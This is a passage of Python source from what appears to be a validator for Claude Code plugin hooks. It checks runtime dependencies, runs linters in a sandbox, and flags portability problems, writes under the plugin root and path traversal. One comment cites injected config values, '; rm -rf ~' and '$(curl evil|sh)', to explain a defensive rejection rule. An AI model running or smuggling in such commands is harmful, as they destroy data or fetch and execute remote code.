    report: ValidationReport,
) -> None:
    """For a Python ScriptRef, verify that the hook's invocation method
    can actually resolve the script's third-party imports.

    Matrix (see TRDD-0028dd34 §6.5):
      interpreter-python + third-party imports                    → MAJOR
      uv-run-script      + PEP 723 covers all imports             → PASSED
      uv-run-script      + PEP 723 missing / incomplete            → MAJOR
      uv-run-with        + --with covers all imports               → PASSED
      uv-run-with        + --with incomplete                      → MAJOR
      venv-python        + SessionStart venv-setup hook present    → PASSED
      venv-python        + no SessionStart setup                   → MINOR
      stdlib-only (any mode)                                      → silent PASS
    """
    if ref.invocation_mode not in (
        "interpreter-python",
        "uv-run-script",
        "uv-run-with",
        "venv-python",
    ):
        return  # non-Python script (node/bash/...) or direct .py — out of scope

    script_path = ref.path
    if not script_path.exists():
        return  # absence reported elsewhere

    plugin_script_dir = plugin_root / "scripts" if plugin_root else None
    imports = detect_python_third_party_imports(script_path, plugin_script_dir)
    if not imports:
        return  # stdlib-only — any invocation style works

    def _covered_by(dep_specs: list[str]) -> tuple[set[str], set[str]]:
        """Set-difference the script's imports against the declared deps,
        expanding each dep through the PyPI→import-name alias map so that
        e.g. `pillow` in dependencies covers `import PIL` in the script.
        """
        declared: set[str] = set()
        for spec in dep_specs:
            declared.update(_import_names_covered_by(spec))
        needed = {re.sub(r"[-_.]+", "_", i).lower() for i in imports}
        missing = needed - declared
        covered = needed & declared
        return covered, missing

    label = f"{script_path.name} (imports: {', '.join(sorted(imports))})"

    if ref.invocation_mode == "interpreter-python":
        report.major(
            f"Hook invokes {label} via plain interpreter — third-party imports "
            f"{sorted(imports)} will fail at runtime unless satisfied via "
            f"`uv run --script` + PEP 723 metadata, `uv run --with`, or a "
            f"${{CLAUDE_PLUGIN_DATA}}/.venv/bin/python set up by a SessionStart hook. "
            f"(Note: do NOT substitute `uvx` — `uvx` / `uv tool run` runs installable "
            f"PyPI packages via entry-points, not local script files with PEP 723 metadata. "
            f"There is no `uvx --script` flag. `uv run --script` is the correct tool here.)"
        )
        return

    if ref.invocation_mode == "uv-run-script":
        deps = detect_pep723_deps(script_path)
        if deps is None:
            report.major(
                f"Hook uses `uv run --script` on {script_path.name} but the "
                f"script has no PEP 723 inline metadata block. Add a `# /// script` "
                f"header declaring dependencies: {sorted(imports)}."
            )
            return
        _, missing = _covered_by(deps)
        if missing:
            report.major(
                f"PEP 723 metadata in {script_path.name} is missing declarations "
                f"for imported third-party modules: {sorted(missing)}. "
                f"Add them to the `dependencies` list in the `# /// script` block."
            )
        else:
            report.passed(
                f"Runtime-dep reconciliation: {script_path.name} via `uv run --script` — "
                f"PEP 723 metadata covers all third-party imports."
            )
        return

    if ref.invocation_mode == "uv-run-with":
        _, missing = _covered_by(list(ref.explicit_deps))
        if missing:
            report.major(
                f"`uv run --with` flags do not cover imported modules "
                f"{sorted(missing)} in {script_path.name}. Add them to --with."
            )
        else:
            report.passed(
                f"Runtime-dep reconciliation: {script_path.name} — `uv run --with` covers all third-party imports."
            )
        return

    if ref.invocation_mode == "venv-python":
        # Look for a SessionStart hook that sets up the venv.
        has_setup = False
        if hooks_json_data:
            sessions = hooks_json_data.get("hooks", {}).get("SessionStart", [])
            for block in sessions if isinstance(sessions, list) else []:
                for h in block.get("hooks", []) if isinstance(block, dict) else []:
                    if not isinstance(h, dict):
                        continue
                    cmd = h.get("command", "")
                    if not isinstance(cmd, str):
                        cmd = ""
                    # v2.1.139 exec-form hooks split the invocation across
                    # `command` + `args` (e.g. command="uv", args=["venv",
                    # "${CLAUDE_PLUGIN_DATA}/.venv"]). Scanning `command` alone
                    # would miss every exec-form venv-setup hook and fire a
                    # false-positive MINOR. Join args onto command so both the
                    # shell form and the exec form are recognised (audit code
                    # #44; mirrors the args-aware suppressor at the not-found
                    # check in validate_command_hook).
                    args = h.get("args", [])
                    if isinstance(args, list):
                        cmd = cmd + " " + " ".join(str(a) for a in args)
                    # Heuristic: any venv-creation or pip-install command targeting
                    # ${CLAUDE_PLUGIN_DATA} counts as setup. Allow flag tokens
                    # (e.g. `uv --quiet venv`) between `uv` and the `venv`
                    # subcommand so exec-form `command="uv", args=["venv", …]`
                    # and flag-prefixed shell forms both match — but NOT
                    # `uv run …` (a non-flag subcommand), which is not venv setup.
                    if "CLAUDE_PLUGIN_DATA" in cmd and re.search(
                        r"\b(uv\s+(?:-\S+\s+)*venv\b|python\s+-m\s+venv|pip\s+install)\b", cmd
                    ):
                        has_setup = True
                        break
                if has_setup:
                    break
        if has_setup:
            report.passed(
                f"Runtime-dep reconciliation: {script_path.name} via "
                f"${{CLAUDE_PLUGIN_DATA}}/.venv/bin/python — SessionStart venv-setup hook present."
            )
        else:
            report.minor(
                f"Hook invokes {script_path.name} via ${{CLAUDE_PLUGIN_DATA}}/.venv/bin/python "
                f"but no SessionStart hook was found that creates the venv (expected: a command "
                f"containing `uv venv` or `pip install` targeting ${{CLAUDE_PLUGIN_DATA}}). "
                f"First-install runs will fail with ImportError for {sorted(imports)}."
            )
        return


def _lint_timeout_scale() -> float:
    """Read CPV_LINT_TIMEOUT_SCALE; callers may extend, not shorten CPV lint budgets.

    A per-file linter timeout is a measurement of host load at that moment,
    not a property of the plugin being validated. A single fixed budget either
    false-blocks a slow/loaded CI runner or is too generous everywhere else.
    One multiplier applied to all four linter budgets (shellcheck/ruff/mypy/
    eslint) lets a caller extend them without CPV inventing a separate env var
    per tool. Invalid numeric values fail fast instead of silently ignoring
    them, so a mistyped override cannot be mistaken for an effective setting.
    """
    raw = os.environ.get("CPV_LINT_TIMEOUT_SCALE")
    if raw is None or raw.strip() == "":
        return 1.0
    try:
        scale = float(raw)
    except ValueError as e:
        raise SystemExit(f"CPV_LINT_TIMEOUT_SCALE={raw!r} is not a valid number") from e
    if scale <= 0:
        raise SystemExit(f"CPV_LINT_TIMEOUT_SCALE={raw!r} must be a positive number")
    if not scale < float("inf"):
        raise SystemExit(f"CPV_LINT_TIMEOUT_SCALE={raw!r} must be finite")
    # The caller may extend the budget, never shorten CPV's chance to check the file.
    return max(1.0, scale)


def _run_lint_with_timeout_retry(
    argv: list[str],
    *,
    timeout: float,
    script_path: Path,
    report: ValidationReport,
    tool_name: str,
) -> subprocess.CompletedProcess[str] | None:
    """Run a linter subprocess, retrying once on timeout (issue #221).

    A timeout measures host load, not a plugin defect -- reporting it as a
    blocking MINOR (which reads as "found an issue") can abort a --strict
    release over nothing the plugin author can fix. Retry once (a transient
    load spike often clears on the second attempt); if it still times out the
    result is genuinely UNKNOWN, so this reports a non-blocking WARNING that
    says so explicitly rather than a MINOR that reads as a finding, and
    returns None so the caller skips processing output that never arrived.
    OSError/SubprocessError are NOT retried here -- they are not a timeout and
    the caller's own except-clause reports them as before.
    """
    scaled = timeout * _lint_timeout_scale()
    try:
        return subprocess.run(argv, capture_output=True, text=True, timeout=scaled)
    except subprocess.TimeoutExpired:
        pass
    try:
        return subprocess.run(argv, capture_output=True, text=True, timeout=scaled)
    except subprocess.TimeoutExpired:
        report.warning(
            f"{tool_name} timed out twice for {script_path.name} "
            f"(budget {scaled:g}s) -- result UNKNOWN, not checked"
        )
        return None


def _hook_mirror_run(
    tool: str,
    script_path: Path,
    report: ValidationReport,
    *,
    timeout: float,
    extra_args: tuple[str, ...],
    tool_name: str,
) -> lint_sandbox.ToolResult | None:
    """Run one hook linter on a one-file mirror through the sandbox (TRDD-Y633WUHQ S3).

    WHY the same module as the engine: a second spawn implementation would drift, and this path used to run
    eslint with the target's own config and mypy with the target's ``plugins=``. ``script_path``'s parent is the
    target root (the plugin tree the file belongs to), so the mirror excludes its config names and every spawn
    runs from the mirror root with CPV's own config. The retry-on-timeout policy of issue #221 stays: one retry,
    then a WARNING that the result is UNKNOWN (never a blocking MINOR).
    """
    target_root = script_path.resolve().parent
    try:
        mirror = lint_sandbox.build_mirror(target_root, [str(script_path)], tool)
    except lint_sandbox.SandboxError as exc:
        report.major(f"{tool_name}: the lint sandbox refused to run ({exc})")
        return None
    try:
        for row in mirror.rows:
            _hook_sandbox_row(report, row)
        scaled = timeout * _lint_timeout_scale()
        result = None
        for _attempt in range(2):
            try:
                result = lint_sandbox.run_tool(
                    tool,
                    mirror,
                    mirror.paths(),
                    target_root=target_root,
                    timeout=scaled,
                    extra_args=extra_args,
                )
            except lint_sandbox.SandboxError as exc:
                report.major(f"{tool_name}: the lint sandbox refused to run ({exc})")
                return None
            if not any(row.code == "timed-out" for row in result.rows):
                break
        if result is None:
            # WHY: a SandboxError on both attempts returns None above; never dereference it.
            return None
        for row in result.rows:
            _hook_sandbox_row(report, row)
        if any(row.code == "timed-out" for row in result.rows):
            report.warning(
                f"{tool_name} timed out twice for {script_path.name} "
                f"(budget {scaled:g}s) -- result UNKNOWN, not checked"
            )
            return None
        return result
    finally:
        mirror.cleanup()


def _hook_sandbox_row(report: ValidationReport, row: lint_sandbox.SandboxRow) -> None:
    """Map a sandbox row onto this module's report (a refusal or a cut-short run is never silence).

    WHY a timeout is skipped here: _hook_mirror_run already reports it as the issue #221 WARNING ("timed out
    twice ... UNKNOWN"), and the sandbox's SKIP_SEVERITY for that row would add a blocking MINOR beside it.
    """
    if row.code == "timed-out":
        return
    if row.severity == "MAJOR":
        report.major(row.message)
    elif row.severity == lint_sandbox.SKIP_SEVERITY:
        report.minor(row.message)
    elif row.severity == "INFO":
        report.info(row.message)
    else:
        report.warning(row.message)


def lint_bash_script(script_path: Path, report: ValidationReport) -> None:
    """Lint a bash script using shellcheck, on a one-file mirror."""
    shellcheck_cmd = resolve_tool_command("shellcheck")
    if not shellcheck_cmd:
        report.minor(f"shellcheck not available locally or via bunx/npx, skipping lint for {script_path.name}")
        return

    try:
        result = _hook_mirror_run(
            "shellcheck",
            script_path,
            report,
            timeout=30,
            extra_args=("-f", "json"),
            tool_name="shellcheck",
        )
        if result is None or result.returncode is None:
            return

        if result.returncode == 0:
            report.passed(f"shellcheck: {script_path.name} OK")
            return

        try:
            issues = json.loads(result.stdout) if result.stdout else []
        except json.JSONDecodeError:
            issues = []

        for issue in issues:
            level = issue.get("level", "warning")
            msg = issue.get("message", "Unknown issue")
            line = issue.get("line", 0)
            code = issue.get("code", "")

            if level == "error":
                report.major(
                    f"shellcheck SC{code}: {msg}",
                    str(script_path),
                    line,
                )
            elif level == "warning":
                report.minor(
                    f"shellcheck SC{code}: {msg}",
                    str(script_path),
                    line,
                )

    except (OSError, subprocess.SubprocessError) as e:
        # Only swallow subprocess/OS flakiness as a soft MINOR. A programming error in CPV itself
        # (TypeError/AttributeError/...) is NOT caught here - it propagates so the bug surfaces loudly.
        report.minor(f"shellcheck error: {e}")


def lint_python_script(script_path: Path, report: ValidationReport) -> None:
    """Lint a Python script using ruff and mypy, on one-file mirrors."""
    ruff_cmd = resolve_tool_command("ruff")
    if ruff_cmd:
        try:
            result = _hook_mirror_run(
                "ruff",
                script_path,
                report,
                timeout=30,
                extra_args=("check", "--select=E,F,W,I", "--ignore=E501,E402", "--output-format=json"),
                tool_name="ruff",
            )
            if result is not None and result.returncode == 0:
                report.passed(f"ruff check: {script_path.name} OK")
            elif result is not None and result.returncode is not None:
                try:
                    issues = json.loads(result.stdout) if result.stdout else []
                except json.JSONDecodeError:
                    issues = []

                for issue in issues:
                    code = issue.get("code", "")
                    msg = issue.get("message", "Unknown issue")
                    loc = issue.get("location", {})
                    line = loc.get("row", 0)

                    report.major(
                        f"ruff {code}: {msg}",
                        str(script_path),
                        line,
                    )

        except (OSError, subprocess.SubprocessError) as e:
            report.minor(f"ruff error: {e}")
    else:
        report.minor(f"ruff not available locally or via uvx, skipping lint for {script_path.name}")

    # Mypy check. --ignore-missing-imports is KEPT deliberately: without it every hook script that imports
    # anything outside its own venv floods the report with "Library stubs not installed" noise. The real
    # "will my import resolve at runtime?" question is answered by reconcile_python_runtime_deps().
    mypy_cmd = resolve_tool_command("mypy")
    if mypy_cmd:
        try:
            result = _hook_mirror_run(
                "mypy",
                script_path,
                report,
                timeout=60,
                extra_args=("--ignore-missing-imports", "--no-error-summary", "--python-executable", sys.executable),
                tool_name="mypy",
            )

            if result is not None and result.returncode == 0:
                report.passed(f"mypy: {script_path.name} OK")
            elif result is not None and result.returncode is not None:
                for line in result.stdout.splitlines():
                    if ": error:" in line:
                        match = re.match(r".*:(\d+):\d*: error: (.+)", line)
                        if match:
                            lineno = int(match.group(1))
                            msg = match.group(2)
                            report.major(
                                f"mypy: {msg}",
                                str(script_path),
                                lineno,
                            )

        except (OSError, subprocess.SubprocessError) as e:
            report.minor(f"mypy error: {e}")
    else:
        report.minor(f"mypy not available locally or via uvx, skipping type check for {script_path.name}")


def lint_js_script(script_path: Path, report: ValidationReport) -> None:
    """Lint a JavaScript/TypeScript script using eslint, on a one-file mirror."""
    eslint_cmd = resolve_tool_command("eslint")
    if not eslint_cmd:
        report.minor(f"eslint not available locally or via bunx/npx, skipping lint for {script_path.name}")
        return

    try:
        result = _hook_mirror_run(
            "eslint",
            script_path,
            report,
            timeout=30,
            extra_args=("--format=json",),
            tool_name="eslint",
        )
        if result is None or result.returncode is None:
            return

        if result.returncode == 0:
            report.passed(f"eslint: {script_path.name} OK")
            return

        try:
            data = json.loads(result.stdout) if result.stdout else []
        except json.JSONDecodeError:
            data = []

        for file_result in data:
            for msg in file_result.get("messages", []):
                severity = msg.get("severity", 1)
                text = msg.get("message", "Unknown issue")
                line = msg.get("line", 0)
                rule = msg.get("ruleId", "")

                if severity >= 2:
                    report.major(
                        f"eslint {rule}: {text}",
                        str(script_path),
                        line,
                    )
                else:
                    report.minor(
                        f"eslint {rule}: {text}",
                        str(script_path),
                        line,
                    )

    except (OSError, subprocess.SubprocessError) as e:
        report.minor(f"eslint error: {e}")


def validate_script(script_path: Path, report: ValidationReport, invocation_mode: str = "direct") -> None:
    """Validate and lint a script file.

    ``invocation_mode`` controls the executable-bit check. Only a ``direct``
    invocation (``./foo.py`` / ``${CLAUDE_PLUGIN_ROOT}/foo.sh`` relying on the
    shebang + the +x bit) needs the file to be executable. A script run THROUGH
    an interpreter (``python3 foo.py``, ``uv run … foo.py``, a venv python,
    ``bash foo.sh``) is READ by the interpreter and does NOT need +x — flagging
    it ``Script not executable`` was a blocking false positive. (audit MAJOR lsp #3)
    """
    if not script_path.exists():
        report.major(f"Script not found: {script_path}")
        return

    # Executable permission is ONLY required for direct (shebang) invocation.
    if invocation_mode == "direct":
        if not os.access(script_path, os.X_OK):
            report.major(f"Script not executable: {script_path.name}")
        else:
            report.passed(f"Script executable: {script_path.name}")

    # Lint based on extension
    suffix = script_path.suffix.lower()
    lang = LINTABLE_EXTENSIONS.get(suffix)

    if lang == "bash":
        lint_bash_script(script_path, report)
    elif lang == "python":
        lint_python_script(script_path, report)
    elif lang in {"javascript", "typescript"}:
        lint_js_script(script_path, report)


# ---------------------------------------------------------------------------
# Cross-platform + persistent-data checks (reusable across hooks.json AND
# agent/skill frontmatter hooks)
# ---------------------------------------------------------------------------

# Detect writes to ${CLAUDE_PLUGIN_ROOT} — that directory is REPLACED on
# every plugin update (~7-day cleanup window). State written there is
# silently destroyed. Plugins must persist data in ${CLAUDE_PLUGIN_DATA}.
_PD_HOOK_WRITE_ROOT_RE = re.compile(
    r"""
    (?:
        # Shell redirect: > "${CLAUDE_PLUGIN_ROOT}/..." or >>$CLAUDE_PLUGIN_ROOT/...
        >>?\s*"?\$\{?CLAUDE_PLUGIN_ROOT\}?
        |
        # Pipe to a write command targeting CLAUDE_PLUGIN_ROOT
        \|\s*(?:tee|sqlite3)\s+(?:-\w+\s+)*"?\$\{?CLAUDE_PLUGIN_ROOT\}?
        |
        # `tee "${CLAUDE_PLUGIN_ROOT}/..."` (no pipe — direct invocation)
        (?:^|\s)(?:tee|sqlite3)\s+(?:-\w+\s+)*"?\$\{?CLAUDE_PLUGIN_ROOT\}?
        |
        # Install/store flags pointing at CLAUDE_PLUGIN_ROOT
        --(?:prefix|target|cache-dir|store-dir|venv-dir|directory|out-dir|output|to|dir)
        (?:\s+|=)"?\$\{?CLAUDE_PLUGIN_ROOT\}?
    )
    """,
    re.VERBOSE,
)

# Bash-only constructs that break on Windows (where the hook runner uses
# cmd.exe / PowerShell, not bash — even when WSL is installed). Plugin
# authors must either write commands in POSIX-portable shell, OR delegate
# to a Python script (recommended).
_BASH_ONLY_RE = re.compile(
    r"""
    (?:
        # `set -e`, `set -eu`, `set -euo`, `set -euo pipefail`. Option chunk
        # is followed by ANY non-letter char (space, semicolon, &&, end-of-string)
        # so all of these match: `set -e;`, `set -e\n`, `set -e &&`, `set -e$`.
        (?:^|[\s;&|])set\s+-(?:eu?o?(?![A-Za-z])|euo\s+pipefail)
        |
        (?:^|[\s;&|])shopt\s+-                          # shopt
        |
        \[\[[^\]]+\]\]                                  # [[ ... ]]
        |
        \$\(<\s*[^)]+\)                                 # $(<file)
        |
        <\([^)]+\)                                      # <(cmd)
        |
        >\([^)]+\)                                      # >(cmd)
        |
        \{[a-zA-Z0-9_,-]+,[a-zA-Z0-9_,-]+\}             # {a,b}
    )
    """,
    re.VERBOSE,
)

# POSIX-only tools that aren't natively packaged on Windows. Flagged unless
# wrapped in an explicit `python3 -c "..."`, `bash -c "..."`, or
# `wsl bash -c "..."` (in which case the user has owned the platform decision).
_POSIX_ONLY_TOOLS = ("jq", "sed", "awk", "shellcheck")
_POSIX_TOOL_RE = re.compile(r"(?:^|[\s;&|])(" + "|".join(_POSIX_ONLY_TOOLS) + r")(?=\s|$)")
_SHELL_WRAPPER_RE = re.compile(r"(?:python3?|node|bash|sh|wsl)\s+-c\b")

# Path-traversal detection (used once per hook command in validate_command_hook).
# Compiled at module scope — like every other regex in this module — so it is
# built once at import rather than recompiled on every validate_command_hook
# call (a plugin can declare many command hooks). Matches `..` path segments
# that escape the plugin root via an env-var prefix or as a path component, in
# both POSIX (/../) and Windows (\..\) forms; checked against the original
# (unresolved) command string because shlex would normalize quoted traversals.
_TRAVERSAL_RE = re.compile(
    r"""
    (?:
        # env-var-prefixed (POSIX forward slash):  ${VAR}/.. or $VAR/..
        \$\{?CLAUDE_[A-Z_]+\}?/\.\./
        |
        # env-var-prefixed (Windows backslash): ${VAR}\.. or $VAR\..
        \$\{?CLAUDE_[A-Z_]+\}?\\\.\.\\
        |
        # POSIX absolute path containing /../ (not //./ or similar)
        /[A-Za-z0-9_.\-]+/\.\./
        |
        # Windows path containing \..\  — matches both C:\foo\..\bar
        # and UNC-style \\server\share\..\bar. Excludes \. escape
        # sequences (e.g. \t, \n) by requiring an actual \..\ segment
        # between path components.
        \\[A-Za-z0-9_.\-]+\\\.\.\\
    )
    """,
    re.VERBOSE,
)


def check_hook_command_cross_platform(
    command: str,
    report: Any,
    *,
    file_label: str | None = None,
) -> None:
    """Run the persistent-data + cross-platform checks against a hook command.

    Shared between:
      - validate_command_hook (hooks defined in hooks/hooks.json or
        plugin.json's `hooks` block)
      - validate_agent.validate_hooks_field (hooks defined in agent
        frontmatter — Claude Code v2.1.109+)
      - validate_skill.validate_hooks_field (hooks defined in skill
        frontmatter)

    Emits:
      - CRITICAL when the command writes runtime state under
        ${CLAUDE_PLUGIN_ROOT} (state lost on every plugin update).
      - MAJOR when the command uses bash-only constructs that break
        on Windows.
      - MINOR when the command invokes a POSIX-only tool directly
        (without a `python3 -c` / `bash -c` shell-decision wrapper).

    The ``report`` parameter is duck-typed: any object with
    ``.critical(msg, file=...)``, ``.major(...)``, ``.minor(...)``
    methods (matching CPV's standard ValidationReport / AgentValidationReport
    / etc. shape) is accepted, so this single function works for every
    validator without coupling to one report class.
    """
    extra = {"file": file_label} if file_label else {}

    if _PD_HOOK_WRITE_ROOT_RE.search(command):
        report.critical(
            "Hook command writes runtime state under ${CLAUDE_PLUGIN_ROOT} — that "
            "directory is REPLACED on every plugin update (~7-day cleanup window) "
            "and the data will be lost. Use ${CLAUDE_PLUGIN_DATA} instead — it "
            "persists across plugin versions. See "
            "https://code.claude.com/docs/en/plugins-reference#persistent-data-directory",
            **extra,
        )

    if _BASH_ONLY_RE.search(command):
        report.major(
            "Hook command uses bash-only constructs (set -euo, [[ ]], $(<...), "
            "process substitution, brace expansion). These break on Windows "
            "where the hook runner uses cmd.exe / PowerShell, not bash. Either "
            "rewrite in POSIX shell, or (recommended) delegate to "
            "${CLAUDE_PLUGIN_ROOT}/scripts/<name>.py — Python is cross-platform "
            "by default.",
            **extra,
        )

    posix_match = _POSIX_TOOL_RE.search(command)
    if posix_match:
        # Skip when the tool is wrapped in an explicit shell decision.
        if not _SHELL_WRAPPER_RE.search(command):
            tool_name = posix_match.group(1)
            report.minor(
                f"Hook command invokes POSIX-only tool '{tool_name}' directly. "
                f"On Windows this requires WSL, scoop, or a manual install. "
                f"For cross-platform plugins, replace with a Python equivalent: "
                f"jq → `json` module, sed → `re.sub`, awk → list comprehension, "
                f"shellcheck → run only in CI on linux runner.",
                **extra,
            )


def validate_command_hook(
    hook: dict[str, Any],
    event_name: str,
    plugin_root: Path | None,
    report: ValidationReport,
    hooks_json_data: dict[str, Any] | None = None,
) -> bool:
    """Validate a command-type hook.

    hooks_json_data is the parsed top-level hooks.json (passed through from
    validate_hooks) so the runtime-dep reconciliation check can look for a
    SessionStart venv-setup hook elsewhere in the same file. Defaults to
    None for backwards compatibility with callers that only have a single
    hook in hand.

    v2.1.139 adds an exec-form alternative ``args: string[]`` that spawns
    the command directly without a shell, so path placeholders never need
    quoting.

    Per the official CC hooks.md schema, ``command`` and ``args`` are
    **complementary**, not mutually exclusive:

      * ``command`` is the executable name or path.
      * ``args`` (optional) switches execution to exec form: ``command``
        is resolved as an executable and spawned directly with ``args``
        as the argv vector, no shell involved.

    The canonical exec form from the docs is::

        {"type": "command", "command": "node",
         "args": ["${CLAUDE_PLUGIN_ROOT}/scripts/format.js", "--fix"]}

    The ONLY warn-worthy "both" scenario the docs call out: in exec form
    ``command`` must be the executable name/path alone — if it is a
    bare name containing whitespace AND ``args`` is present, the spawn
    fails. We emit MINOR for that specific shape so the author catches
    it pre-publish; CC also logs a runtime warning.

    When ``args`` is used we synthesize a space-joined string for the
    existing portability checks (the same script/path/traversal patterns
    are runtime hazards in either form).

    Issue #24 history: v2.83.0 incorrectly flagged ``command`` + ``args``
    as mutually exclusive, blocking every plugin using the canonical
    exec form. v2.87.0 (this code) reverts that and adds the targeted
    bare-name-with-whitespace check instead.
    """
    has_command = "command" in hook
    has_args = "args" in hook

    if not has_command and not has_args:
        report.critical(
            "Command hook missing required 'command' or 'args' field "
            "(v2.1.139 adds 'args: string[]' as the exec-form companion to 'command')"
        )
        return False

    # Validate ``command`` shape when present (required in both shell and exec form).
    if has_command:
        command = hook["command"]
        if not isinstance(command, str):
            report.critical(f"'command' must be a string, got {type(command).__name__}")
            return False
        if not command.strip():
            report.critical("'command' cannot be empty")
            return False

    # Validate ``args`` shape when present (exec form).
    args_val: list[str] | None = None
    if has_args:
        raw_args = hook["args"]
        if not isinstance(raw_args, list):
            report.critical(f"'args' must be a list of strings (v2.1.139 exec form), got {type(raw_args).__name__}")
            return False
        if not raw_args:
            report.critical("'args' cannot be an empty list — exec form needs at least one argument")
            return False
        for i, element in enumerate(raw_args):
            if not isinstance(element, str):
                report.critical(f"'args[{i}]' must be a string, got {type(element).__name__} (v2.1.139 args: string[])")
                return False
        args_val = raw_args

    # Synthesize the effective command string for downstream portability checks.
    # Three shapes (per hooks.md):
    #   shell form: command only            → use command verbatim
    #   exec form (canonical): command + args → space-join command and args
    #   args-only legacy form: args only    → space-join args (argv[0] is the exe)
    if has_command and has_args:
        # Bare-name-with-whitespace exec-form check (the only docs-called-out hazard).
        cmd_str = hook["command"].strip()
        if "/" not in cmd_str and "\\" not in cmd_str and " " in cmd_str:
            report.minor(
                "Exec form (command + args): 'command' should be a bare executable "
                "name or full path — embedding additional whitespace-separated tokens "
                "(e.g. \"node script.js\") alongside 'args' will cause CC to log a "
                "runtime warning and the spawn will fail. Either move those tokens "
                "into 'args', or remove 'args' to switch to shell form."
            )
        # Effective command for downstream checks: argv0 + args.
        command = (hook["command"] + " " + " ".join(args_val or [])).strip()
        report.passed(f"Exec form: command='{hook['command'][:30]}', args={len(args_val or [])} token(s)")
    elif has_command:
        command = hook["command"]
        report.passed(f"Command (shell form): {command[:60]}...")
    else:
        # args-only legacy form: argv[0] is the executable.
        assert args_val is not None  # has_args is True
        command = " ".join(args_val)
        report.passed(f"Args (exec form, args-only, {len(args_val)} token(s)): {command[:60]}...")

    # -------------------------------------------------------------------------
    # CC v2.1.207 — ${user_config.*} in a SHELL-FORM hook command is REJECTED.
    # -------------------------------------------------------------------------
    # WHY (full rationale at USER_CONFIG_INTERP_RE, top of this module): a
    # shell-form command is ONE string handed to a shell, so a config value
    # carrying `; rm -rf ~` or `$(curl evil|sh)` escapes its argument slot and
    # EXECUTES. Claude Code now refuses to run such a hook, so it is BROKEN at
    # runtime as well as unsafe — CRITICAL, not a warning.
    #
    # `hook_is_exec_form` is the discriminator and it is the entire rule: in
    # exec form the SAME token sits in the `args` argv vector, no shell parses
    # it, and that is precisely the fix the changelog prescribes. Never flag it.
    # `$CLAUDE_PLUGIN_OPTION_<KEY>` is an env read (the other prescribed fix),
    # not an interpolation — it cannot match the token grammar, so it likewise
    # never fires here. Do not "simplify" this into a plain token search.
    #
    # NOTE it does not `return False`: this is a content defect, not a shape
    # error, so the remaining portability/script checks still have work to do.
    if has_command and not hook_is_exec_form(hook):
        shell_form_tokens = find_user_config_interpolations(hook["command"])
        if shell_form_tokens:
            report.critical(
                user_config_shell_finding(
                    "hook", shell_form_tokens, f"{event_name} command hook"
                )
            )
        # CC v2.1.281: `claude plugin validate` warns when a shell-form hook leaves
        # ${CLAUDE_PLUGIN_ROOT} unquoted — the substituted path is word-split by the
        # shell, so the hook breaks on any plugin path containing a space (iCloud /
        # Google Drive installs on macOS). WARNING, never blocking: CC itself only
        # warns. Exec form is exempt (checked above): no shell parses `args`.
        if unquoted_plugin_root_in_shell(hook["command"]):
            report.warning(
                f"{event_name} command hook uses ${{CLAUDE_PLUGIN_ROOT}} unquoted in a "
                "shell-form command — it breaks on plugin paths with spaces "
                '(CC v2.1.281 `claude plugin validate` warns on this). Quote it: '
                '"${CLAUDE_PLUGIN_ROOT}/script.sh", or use exec form (`args`).'
            )

    # Check for hardcoded absolute paths — plugins must use env vars for portability
    cmd_first_token = command.strip().split()[0] if command.strip() else ""
    # Strip quotes from the token
    cmd_first_token = cmd_first_token.strip("'\"")
    if (
        cmd_first_token.startswith("/")
        and not cmd_first_token.startswith("${")
        and not cmd_first_token.startswith("$CLAUDE_")
    ):
        report.major(
            f"Command uses absolute path '{cmd_first_token}' — use ${{CLAUDE_PLUGIN_ROOT}} or ${{CLAUDE_PROJECT_DIR}} for portability"
        )

    # Bash command portability checks
    stripped_cmd = command.strip()

    # 3a: Script file as first token without an explicit interpreter prefix
    script_extensions = {".py", ".js", ".ts", ".sh", ".rb", ".pl"}
    if cmd_first_token and any(cmd_first_token.endswith(ext) for ext in script_extensions):
        # Check if the script is being invoked directly (first token) vs via an interpreter
        # e.g. "python3 script.py" -> first token is "python3", second is script -> OK
        # e.g. "./script.py" -> first token IS the script -> warn
        cmd_tokens = command.strip().split()
        interpreter_names = {"python", "python3", "node", "bun", "deno", "bash", "sh", "ruby", "perl", "env"}
        has_interpreter = len(cmd_tokens) >= 2 and cmd_tokens[0] in interpreter_names
        if not has_interpreter:
            report.minor(
                f"Command runs '{cmd_first_token}' without an explicit interpreter — add one (e.g. python3, node, bash) for cross-platform reliability"
            )

    # 3b: Tilde path that may not expand in hook commands
    if re.search(r"(^|\s)~/", stripped_cmd):
        report.minor(
            "Command uses '~/' path — tilde expansion may not work in hook commands. Use $HOME/ or ${CLAUDE_PLUGIN_ROOT}/ instead."
        )

    # 3c: Bare 'cd' without chained command (no effect in fresh shell)
    if (
        (stripped_cmd.startswith("cd ") or stripped_cmd == "cd")
        and "&&" not in stripped_cmd
        and ";" not in stripped_cmd
    ):
        report.minor(
            "'cd' alone has no effect — each hook runs in a fresh shell. Combine with your command: 'cd /dir && your-command'"
        )

    # 3d: Windows-style backslash paths. JSON parsing has already un-escaped
    # `\\` → `\`, so by the time we see the command string the backslashes
    # are single chars. Match either a drive-letter prefix (`C:\`) or a
    # path-segment separator where a backslash is followed by an alphanumeric
    # path component (`\scripts`). We require the backslash to come after a
    # path-ish anchor (start of token, `/`, or drive colon) to avoid matching
    # escape sequences like `\n` / `\t` that can legitimately appear inside
    # quoted string arguments.
    if re.search(r"[A-Za-z]:\\[A-Za-z0-9_.\- ]|(?:^|[\s/])\\[A-Za-z]", command):
        report.minor(
            "Command contains Windows-style backslash paths — use forward slashes for cross-platform compatibility"
        )

    # 3e: Path-traversal detection. Hook commands MUST NOT reference script
    # paths that escape the plugin root via `..` segments. A path like
    # `${CLAUDE_PLUGIN_ROOT}/../other-plugin/foo.py` breaks plugin isolation
    # and may violate the security model. Same rule for `${CLAUDE_PROJECT_DIR}`,
    # `${CLAUDE_PLUGIN_DATA}`, and bare `$HOME` references. The matcher
    # (_TRAVERSAL_RE) is compiled once at module scope.
    if _TRAVERSAL_RE.search(command):
        report.warning(
            "Command contains a `..` path segment that escapes the plugin/project root — "
            "this is a path-traversal pattern that may break plugin isolation or enable "
            "cross-plugin interference. If the traversal is intentional (e.g. accessing "
            "a sibling directory in a monorepo), document it; otherwise rewrite the path "
            "to reference `${CLAUDE_PLUGIN_ROOT}/...` or `${CLAUDE_PROJECT_DIR}/...` directly."
        )

    # 3f-3h: persistent-data + cross-platform checks (extracted into a
    # reusable function so frontmatter hooks in agents/ + skills/ benefit
    # from the same validations).
    check_hook_command_cross_platform(command, report)

    # Relative path without $CLAUDE_PLUGIN_ROOT or $CLAUDE_PLUGIN_DATA — may not resolve at runtime
    if (
